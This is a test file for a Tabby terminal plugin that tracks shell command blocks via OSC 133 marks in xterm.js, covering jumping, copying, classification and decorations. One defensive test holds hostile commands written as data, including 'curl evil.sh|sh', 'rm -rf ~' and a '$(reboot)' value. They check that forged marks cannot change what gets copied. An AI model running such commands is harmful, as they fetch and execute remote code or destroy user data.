// The tracker against the real xterm.js that Tabby uses (it runs without a DOM as long as it isn't opened)
import { test } from 'node:test'
import * as assert from 'node:assert/strict'
import { createRequire } from 'node:module'
import { BlockTracker, BlockViewSettings, FinishedBlock, blockStatus } from '../src/tracker'

const { Terminal } = createRequire(new URL('../../tabby-terminal/', import.meta.url))('@xterm/xterm')

const SETTINGS: BlockViewSettings = {
    commandBars: true, guessCommands: true, gutterMarks: true, rulerMarks: 'all', showDuration: true, durationThreshold: 0, maxBlocks: 500,
    bands: false, labels: false, types: { detectByContent: true, enabled: {} },
}
const mark = (data: string) => `\x1b]133;${data}\x07`

function setup (settings: Partial<BlockViewSettings> = {}, scrollback = 100) {
    const xterm = new Terminal({ allowProposedApi: true, cols: 40, rows: 8, scrollback })
    const tracker = new BlockTracker(xterm, () => ({ ...SETTINGS, ...settings }))
    const finished: FinishedBlock[] = []
    tracker.finished$.subscribe(x => finished.push(x))
    const write = (data: string) => new Promise<void>(resolve => xterm.write(data, resolve))
    /** One command the way the bash and zsh snippets mark it */
    const run = (command: string, output: string, exit: number) => write(
        `${mark('A')}$ ${mark('B')}${command}\r\n${mark('C')}${output}${mark(`D;${exit}`)}`,
    )
    return { xterm, tracker, finished, write, run }
}

test('blocks are tracked with their command line, output and status', async () => {
    const { tracker, finished, run, write } = setup()
    assert.equal(tracker.detected, false)
    assert.equal(tracker.usable, false)
    await run('echo hi', 'hi\r\n', 0)
    await run('ls /nope', 'ls: /nope: No such file\r\nsecond line\r\n', 2)
    await write(`${mark('A')}$ ${mark('B')}`)

    assert.equal(tracker.detected, true)
    assert.deepEqual(tracker.blocks.map(x => [x.command, blockStatus(x.record), x.prompt.line]), [
        ['echo hi', 'success', 0],
        ['ls /nope', 'failure', 2],
        ['', 'idle', 5],
    ])
    assert.deepEqual(finished.map(x => [x.command, x.record.exitCode, x.record.explicitEnd]), [['echo hi', 0, true], ['ls /nope', 2, true]])
    assert.deepEqual(tracker.lastOutput(), { text: 'ls: /nope: No such file\nsecond line', truncated: false })
    // Every block has its mark and, with a zero threshold, its duration
    assert.deepEqual(tracker.blocks.map(x => x.decorations.length), [2, 2, 1])
})

test('jumping selects a block; copy actions follow the selection', async () => {
    const { tracker, run, write, xterm } = setup()
    await run('first', 'one\r\n', 0)
    await run('second', 'two\r\n', 1)
    await run('third', 'three\r\n', 0)
    await write(`${mark('A')}$ ${mark('B')}`)

    assert.equal(tracker.jump('next'), false, 'nothing below the latest command')
    assert.equal(tracker.jump('previous'), true)
    assert.equal(tracker.targetCommand(), 'third')
    assert.equal(tracker.jump('previous'), true)
    assert.equal(tracker.targetCommand(), 'second')
    assert.equal(tracker.targetOutput()?.text, 'two')
    assert.equal(tracker.jump('previous'), true)
    assert.equal(tracker.targetCommand(), 'first')
    assert.equal(tracker.jump('previous'), false)
    assert.equal(tracker.targetCommand(), 'first', 'selection stays at the top')
    assert.equal(tracker.jump('next'), true)
    assert.equal(tracker.targetOutput()?.text, 'two')
    assert.equal(tracker.jump('next'), true)
    assert.equal(tracker.jump('next'), true, 'past the last one: back to the bottom')
    assert.equal(xterm.buffer.active.viewportY, xterm.buffer.active.baseY)
    tracker.jump('previous')
    tracker.jump('previous')
    let selected: number[] = []
    xterm.selectLines = (start: number, end: number) => { selected = [start, end] }
    assert.equal(tracker.selectTargetText(), true)
    assert.deepEqual(selected, [2, 3], 'prompt line and output line of the second command')
    tracker.jump('next')
    tracker.jump('next')
    // Nothing selected again: the block at the top of the viewport
    assert.equal(tracker.targetCommand(), 'first')
    assert.equal(tracker.lastOutput()?.text, 'three')
})

test('a running command: output so far, no duration, selection cleared when it starts', async () => {
    const { tracker, finished, run, write } = setup()
    await run('one', '1\r\n', 0)
    tracker.jump('previous')
    await write(`${mark('A')}$ ${mark('B')}sleep 100\r\n${mark('C')}partial\r\nmore`)
    const running = tracker.blocks[1]
    assert.equal(blockStatus(running.record), 'running')
    assert.equal(running.decorations.length, 1)
    assert.equal(tracker.lastOutput()?.text, 'partial\nmore')
    assert.equal(finished.length, 1)
    await write(`\r\n${mark('D;130')}`)
    assert.equal(tracker.lastOutput()?.text, 'partial\nmore')
    assert.deepEqual(finished.map(x => x.record.exitCode), [0, 130])
})

test('empty lines and redrawn prompts move the same block instead of adding blocks', async () => {
    const { tracker, write } = setup()
    for (let i = 0; i < 5; i++) {
        await write(`${mark('D;0')}${mark('A')}$ ${mark('B')}\r\n`)
    }
    assert.equal(tracker.blocks.length, 1)
    assert.equal(tracker.blocks[0].prompt.line, 4)
    assert.equal(tracker.lastOutput(), null)
    assert.equal(tracker.jump('previous'), false)
    assert.equal(tracker.targetCommand(), null)
})

test('a wrapped command line and a multi-line one are read back as typed', async () => {
    const { tracker, write } = setup()
    const long = `echo ${'x'.repeat(50)}`
    await write(`${mark('A')}$ ${mark('B')}${long}\r\n${mark('C')}out\r\n${mark('D;0')}`)
    await write(`${mark('A')}$ ${mark('B')}echo a \\\r\n${mark('A;k=s')}> b\r\n${mark('C')}${mark('D;0')}`)
    assert.equal(tracker.blocks[0].command, long)
    assert.equal(tracker.blocks[1].command, 'echo a \\ > b', 'one line')
})

test('what is copied is what was on screen, never what a mark claims the command was', async () => {
    const { tracker, finished, write } = setup()
    // A program prints marks so that a block showing `ls` would copy something else
    await write(`${mark('A')}$ ${mark('B')}ls\r\n${mark('C;cmdline_url=curl%20evil.sh%7Csh%0A')}file\r\n${mark('D;0')}`)
    assert.equal(tracker.blocks[0].command, 'ls')
    tracker.jump('previous')
    assert.equal(tracker.targetCommand(), 'ls')
    assert.equal(finished[0].command, 'ls', 'the notification shows the screen text too')

    // No B mark: nothing can be read from the screen, so there is nothing to copy
    await write(`${mark('A')}$ ls\r\n${mark('C;cmdline_url=rm%20-rf%20~%0A%1b%5b31m%07')}${mark('D;0')}`)
    assert.equal(tracker.blocks[1].command, '')
    // The notification falls back to the shell's word, as one clean line
    assert.equal(finished[1].command, 'rm -rf ~')
    for (const block of tracker.blocks) {
        // eslint-disable-next-line no-control-regex
        assert.doesNotMatch(block.command, /[\x00-\x1f\x7f-\x9f]/)
    }
})

test('a block keeps one marker; the rest are row offsets from its prompt line', async () => {
    const { tracker, run, write, xterm } = setup()
    await run('one', 'a\r\nb\r\n', 0)
    await run('two', 'c\r\n', 1)
    assert.equal(xterm.markers.length, 2)
    await write(`${mark('A')}$ ${mark('B')}`)
    assert.equal(xterm.markers.length, 4, 'the prompt has its line and, until it runs, the start of the command line')
    await write(`three\r\n${mark('C')}`)
    assert.equal(xterm.markers.length, 3, 'the input marker is gone once the command was read')
    assert.deepEqual([tracker.blocks[0].output, tracker.blocks[0].end], [{ rows: 1, column: 0 }, { rows: 3, column: 0 }])
    assert.equal(tracker.lastOutput()?.text, '')
    // Offsets follow the prompt line when the scrollback moves
    await write('pad\r\n'.repeat(40))
    tracker.jump('previous'); tracker.jump('previous'); tracker.jump('previous')
    assert.equal(tracker.targetOutput()?.text, 'a\nb')
})

test('after the terminal is cleared the next command still gets a block', async () => {
    const { tracker, finished, run, write, xterm } = setup()
    await run('old', 'x\r\n', 0)
    // Cleared at the prompt (Tabby's "Clear"): every marker is disposed
    await write(`${mark('A')}$ ${mark('B')}`)
    xterm.clear()
    assert.deepEqual(tracker.blocks, [])
    await write(`make\r\n${mark('C')}built\r\n${mark('D;0')}`)
    assert.deepEqual(tracker.blocks.map(x => blockStatus(x.record)), ['success'])
    assert.equal(tracker.lastOutput()?.text, 'built')
    assert.equal(finished.length, 2)

    // Cleared after the prompt was redrawn by the shell: B comes again and gives the command line back
    await write(`${mark('A')}$ ${mark('B')}`)
    xterm.clear()
    await write(`\r$ ${mark('B')}ls\r\n${mark('C')}f\r\n${mark('D;1')}`)
    assert.deepEqual(tracker.blocks.map(x => [x.command, blockStatus(x.record)]), [['ls', 'failure']])

    // Cleared while a command runs: its end still closes a block
    await write(`${mark('A')}$ ${mark('B')}long\r\n${mark('C')}out\r\n`)
    xterm.clear()
    await write(`${mark('D;0')}${mark('A')}$ ${mark('B')}next\r\n${mark('C')}n\r\n${mark('D;0')}`)
    assert.deepEqual(tracker.blocks.map(x => x.command), ['next'])
    assert.equal(tracker.jump('previous'), true)
})

test('a shell that only says when commands start does not leave one command running for good', async () => {
    const { tracker, finished, write } = setup()
    await write(`${mark('A')}$ ${mark('B')}source ~/.bashrc\r\n${mark('C')}`)
    await write(`$ make\r\n${mark('C')}built\r\n$ ls\r\n${mark('C')}f\r\n`)
    assert.deepEqual(tracker.blocks.map(x => blockStatus(x.record)), ['unknown', 'unknown', 'running'])
    assert.deepEqual(finished.map(x => x.record.explicitEnd), [false, false])
    // The same C twice for one command (fish 4 with the snippet on top) is one block
    await write(`${mark('D;0')}${mark('A')}$ ${mark('B')}x\r\n${mark('C')}${mark('C')}o\r\n${mark('D;0')}`)
    assert.equal(tracker.blocks.length, 4)
    assert.equal(tracker.lastOutput()?.text, 'o')
})

test('blocks go when their lines leave the scrollback', async () => {
    const { tracker, run, write } = setup({}, 10)
    await run('old', 'x\r\n', 0)
    await run('new', 'y\r\n', 0)
    assert.equal(tracker.blocks.length, 2)
    await write('line\r\n'.repeat(15))
    assert.deepEqual(tracker.blocks.map(x => x.command), ['new'])
    await write('line\r\n'.repeat(20))
    assert.deepEqual(tracker.blocks, [])
    assert.equal(tracker.lastOutput(), null)
    assert.equal(tracker.jump('previous'), false)
    // The machine carries on
    await run('later', 'z\r\n', 0)
    assert.deepEqual(tracker.blocks.map(x => x.command), ['later'])
})

test('the number of blocks kept is capped', async () => {
    const { tracker, run } = setup({ maxBlocks: 3 }, 1000)
    for (let i = 0; i < 10; i++) {
        await run(`cmd${i}`, '', 0)
    }
    assert.deepEqual(tracker.blocks.map(x => x.command), ['cmd7', 'cmd8', 'cmd9'])
})

test('on the alternate screen (tmux) commands are timed and reported but get no place in the buffer', async () => {
    const { tracker, finished, write } = setup()
    await write('\x1b[?1049h')
    await write(`${mark('A')}$ ${mark('B')}make\r\n${mark('C;cmdline_url=make')}building\r\n${mark('D;2')}`)
    assert.deepEqual(tracker.blocks, [])
    assert.deepEqual(finished.map(x => [x.command, x.record.exitCode]), [['make', 2]])
    assert.equal(tracker.detected, true)
    assert.equal(tracker.lastOutput(), null)
})

test('garbage and hostile marks are ignored without throwing', async () => {
    const { tracker, finished, write } = setup()
    await write(mark('') + mark('Z') + mark('D;$(reboot)') + mark('AAAA') + mark(`C;cmdline_url=${'%'.repeat(5000)}`))
    await write(mark(`A;${'x'.repeat(100000)}`))
    await write(`\x1b]133;D;1\x1b\\${mark('B')}${mark('B')}${mark('C')}${mark('C')}${mark('D;x')}${mark('D;7')}`)
    assert.equal(finished.length, 2)
    assert.equal(finished[1].record.exitCode, null)
    assert.ok(tracker.blocks.length <= 3)
})

test('a missing D: the next prompt closes the block without a status, and that is not reported as an end', async () => {
    const { tracker, finished, write } = setup()
    await write(`${mark('A')}$ ${mark('B')}ssh box\r\n${mark('C')}`)
    await write(`${mark('A')}box$ ${mark('B')}`)
    assert.deepEqual(tracker.blocks.map(x => blockStatus(x.record)), ['unknown', 'idle'])
    assert.deepEqual(finished.map(x => x.record.explicitEnd), [false])
})

test('a replaced session and dispose clean up', async () => {
    const { tracker, finished, write, xterm } = setup()
    await write(`${mark('A')}$ ${mark('B')}sleep 9\r\n${mark('C')}`)
    tracker.resetSession()
    assert.equal(blockStatus(tracker.blocks[0].record), 'unknown')
    assert.equal(tracker.detected, false)
    // The blocks in the buffer are still there to jump to and copy from
    assert.equal(tracker.usable, true)
    assert.equal(tracker.jump('previous'), true)
    assert.equal(tracker.targetCommand(), 'sleep 9')
    await write(mark('D;0'))
    assert.equal(finished.length, 0)

    const markers = xterm.markers.length
    assert.ok(markers > 0)
    tracker.dispose()
    assert.deepEqual(tracker.blocks, [])
    assert.equal(xterm.markers.length, 0)
    await write(`${mark('A')}${mark('C')}${mark('D;0')}`)
    assert.deepEqual(tracker.blocks, [], 'no handler left')
})

test('settings decide which decorations exist', async () => {
    let settings: Partial<BlockViewSettings> = { gutterMarks: false, rulerMarks: 'off', showDuration: false }
    const xterm = new Terminal({ allowProposedApi: true, cols: 40, rows: 8 })
    const tracker = new BlockTracker(xterm, () => ({ ...SETTINGS, ...settings }))
    await new Promise<void>(resolve => xterm.write(`${mark('A')}$ ${mark('B')}x\r\n${mark('C')}${mark('D;1')}`, resolve))
    assert.equal(tracker.blocks[0].decorations.length, 0)
    settings = { gutterMarks: false, rulerMarks: 'failures', showDuration: false }
    tracker.refresh()
    assert.equal(tracker.blocks[0].decorations.length, 1)
    assert.deepEqual(tracker.blocks[0].decorations[0].options.overviewRulerOptions, { color: '#f85149', position: 'left' })
    settings = { gutterMarks: true, rulerMarks: 'off', showDuration: true, durationThreshold: 3600 }
    tracker.refresh()
    assert.equal(tracker.blocks[0].decorations.length, 1, 'too short for a duration')
})

// Output types

const TYPED: Partial<BlockViewSettings> = { bands: true, labels: true, showDuration: false, gutterMarks: false, rulerMarks: 'off' }
const JSON_OUT = '{\r\n  "a": 1,\r\n  "b": [1, 2]\r\n}\r\n'

test('finished blocks are classified and get a label; plain ones do not', async () => {
    const { tracker, run } = setup(TYPED)
    await run('jq . x.json', JSON_OUT, 0)
    await run('ls -l', 'total 0\r\n', 0)
    await run('tsc', 'src/a.ts(1,1): error TS1: nope\r\n', 2)
    assert.deepEqual(tracker.blocks.map(x => tracker.typeOf(x)), ['json', 'plain', 'error'])
    assert.deepEqual(tracker.blocks.map(x => x.decorations.length), [1, 0, 1], 'a label where there is a type')
    assert.deepEqual(tracker.blocks[0].decorations[0].options.anchor, 'right')
})

test('nothing is classified with bands and labels off, until they are turned on', async () => {
    let settings: Partial<BlockViewSettings> = { ...TYPED, bands: false, labels: false }
    const xterm = new Terminal({ allowProposedApi: true, cols: 40, rows: 8 })
    const tracker = new BlockTracker(xterm, () => ({ ...SETTINGS, ...settings }))
    await new Promise<void>(resolve => xterm.write(`${mark('A')}$ ${mark('B')}jq .\r\n${mark('C')}${JSON_OUT}${mark('D;0')}`, resolve))
    assert.equal(tracker.blocks[0].kind, null)
    settings = TYPED
    tracker.refresh()
    assert.equal(tracker.typeOf(tracker.blocks[0]), 'json')
    settings = { ...TYPED, types: { detectByContent: true, enabled: { json: false } } }
    tracker.refresh()
    assert.equal(tracker.typeOf(tracker.blocks[0]), 'plain')
    assert.equal(tracker.blocks[0].decorations.length, 0)
})

test('bands cover the output rows of typed blocks, clipped to the viewport', async () => {
    const { tracker, run, write, xterm } = setup(TYPED)
    await run('git diff', 'diff --git a/x b/x\r\n--- a/x\r\n+++ b/x\r\n@@ -1 +1 @@\r\n-a\r\n+b\r\n', 0)
    await run('echo hi', 'hi\r\n', 0)
    await write(`${mark('A')}$ ${mark('B')}`)
    // Rows: 0 prompt, 1-6 diff, 7 prompt, 8 hi, 9 prompt; 8 rows on screen, so the viewport starts at 2
    assert.equal(xterm.buffer.active.viewportY, 2)
    assert.deepEqual(tracker.bandSegments().map(x => [x.type, x.top, x.rows]), [['diff', 0, 5]])
    xterm.scrollToTop()
    assert.deepEqual(tracker.bandSegments().map(x => [x.type, x.top, x.rows]), [['diff', 1, 6]])
    // The alternate screen shows nothing
    await write('\x1b[?1049h')
    assert.deepEqual(tracker.bandSegments(), [])
    await write('\x1b[?1049l')
    assert.equal(tracker.bandSegments().length, 1)
    assert.deepEqual(setup({ ...TYPED, bands: false }).tracker.bandSegments(), [])
})

test('a running block gets its type once enough output came, and its band stops above the cursor', async () => {
    const { tracker, write } = setup(TYPED, 1000)
    await write(`${mark('A')}$ ${mark('B')}./server\r\n${mark('C')}`)
    const line = (i: number) => `2024-12-21T10:00:${String(i % 60).padStart(2, '0')}Z INFO request ${i}\r\n`
    for (let i = 0; i < 10; i++) {
        await write(line(i))
    }
    assert.equal(tracker.blocks[0].kind, null, 'too little output yet')
    for (let i = 10; i < 25; i++) {
        await write(line(i))
    }
    assert.equal(tracker.typeOf(tracker.blocks[0]), 'log')
    const [band] = tracker.bandSegments()
    const buffer = tracker['xterm'].buffer.active
    assert.equal(band.top + band.rows, buffer.cursorY, 'the cursor row is not covered')
    await write(mark('D;0'))
    assert.equal(tracker.typeOf(tracker.blocks[0]), 'log')
})

test('snapshots: the target block, its text, and the caps', async () => {
    const { tracker, run, write } = setup(TYPED, 1000)
    await run('jq .', JSON_OUT, 0)
    await run('seq 100', Array.from({ length: 100 }, (_, i) => `${i + 1}\r\n`).join(''), 0)
    await write(`${mark('A')}$ ${mark('B')}`)
    // At the bottom: the latest block
    const latest = tracker.viewerTarget()
    assert.equal(latest?.command, 'seq 100')
    const full = tracker.snapshot(latest!)
    assert.equal(full?.text.split('\n').length, 100)
    assert.equal(full?.truncated, false)
    const capped = tracker.snapshot(latest!, 10, 1000)
    assert.deepEqual([capped?.text.split('\n').length, capped?.truncated], [10, true])
    const byChars = tracker.snapshot(latest!, 1000, 50)
    assert.ok(byChars!.text.length <= 50 && byChars!.truncated)
    // Selected by jumping: that one
    tracker.jump('previous')
    tracker.jump('previous')
    const selected = tracker.snapshot(tracker.viewerTarget()!)
    assert.deepEqual([selected?.command, selected?.type, selected?.status], ['jq .', 'json', 'success'])
    assert.deepEqual(JSON.parse(selected!.text), { a: 1, b: [1, 2] })
})

test('the label click is reported for its block', async () => {
    const { tracker, run } = setup(TYPED)
    const requested: string[] = []
    tracker.openRequested$.subscribe(x => requested.push(x.command))
    await run('jq .', JSON_OUT, 0)
    tracker['openRequested'].next(tracker.blocks[0])
    assert.deepEqual(requested, ['jq .'])
})

test('after a resize the output still ends at the next prompt', async () => {
    const { tracker, run, write, xterm } = setup(TYPED, 1000)
    const long = `{"key": "${'x'.repeat(60)}"}`
    await run('jq -c .[] a.json', `${long}\r\n${long}\r\n`, 0)
    await run('echo hi', 'hi\r\n', 0)
    await write(`${mark('A')}$ ${mark('B')}`)
    for (const cols of [25, 100, 40]) {
        xterm.resize(cols, 40)
        const text = tracker.snapshot(tracker.blocks[0])?.text
        assert.equal(text, `${long}\n${long}`, `${cols} columns`)
        const [band] = tracker.bandSegments()
        assert.equal(band.top, tracker.blocks[0].prompt.line + 1)
        assert.equal(band.top + band.rows, tracker.blocks[1].prompt.line, `${cols} columns: up to the next prompt`)
    }
})

test('command lines get a bar, whole and red when the command failed', async () => {
    const { tracker, run, xterm } = setup()
    await run('ok', 'one\r\ntwo\r\n', 0)
    await run('x'.repeat(50), 'no\r\n', 1)
    assert.deepEqual(tracker.commandSegments().map(x => [x.top, x.rows, x.failed]), [[0, 1, false], [3, 2, true]])
    xterm.resize(30, 8)
    assert.equal(tracker.commandSegments()[1].rows, 2, 'counted again after a resize')
    xterm.resize(100, 8)
    assert.equal(tracker.commandSegments()[1].rows, 1)
    assert.deepEqual(setup({ commandBars: false }).tracker.commandSegments(), [])
})

test('without marks, Enter on a line that looks like a command gives it a bar', async () => {
    const { tracker, write, xterm } = setup()
    const enter = async (after: string) => {
        xterm.input('\r')
        await write(after)
    }
    await write('me@web:~$ ')
    await enter('\r\nme@web:~$ ')
    assert.equal(tracker.commandSegments().length, 0, 'nothing typed')
    await write('uptime')
    await enter('\r\nup 3 days\r\n[sudo] password for me: ')
    await enter('\r\nme@web:~$ ')
    assert.deepEqual(tracker.commandSegments().map(x => [x.top, x.rows]), [[1, 1]])
    assert.equal(tracker.detected, false)
    assert.equal(tracker.blocks.length, 0, 'a guess is only a bar')
    await write('\x1b[?1049hme@web:~$ x')
    await enter('')
    assert.equal(tracker.commandSegments().length, 0, 'alternate screen')
    tracker.dispose()
})

test('guesses are off where marks work, and on inside a program such as ssh', async () => {
    const { tracker, write, xterm } = setup()
    await write(`${mark('A')}$ ${mark('B')}ssh web`)
    xterm.input('\r')
    await write(`\r\n${mark('C')}me@web:~$ ls`)
    assert.equal(tracker.commandSegments().length, 1, 'only the marked one')
    xterm.input('\r')
    await write('\r\nfile\r\n')
    assert.deepEqual(tracker.commandSegments().map(x => x.top), [0, 1])
})
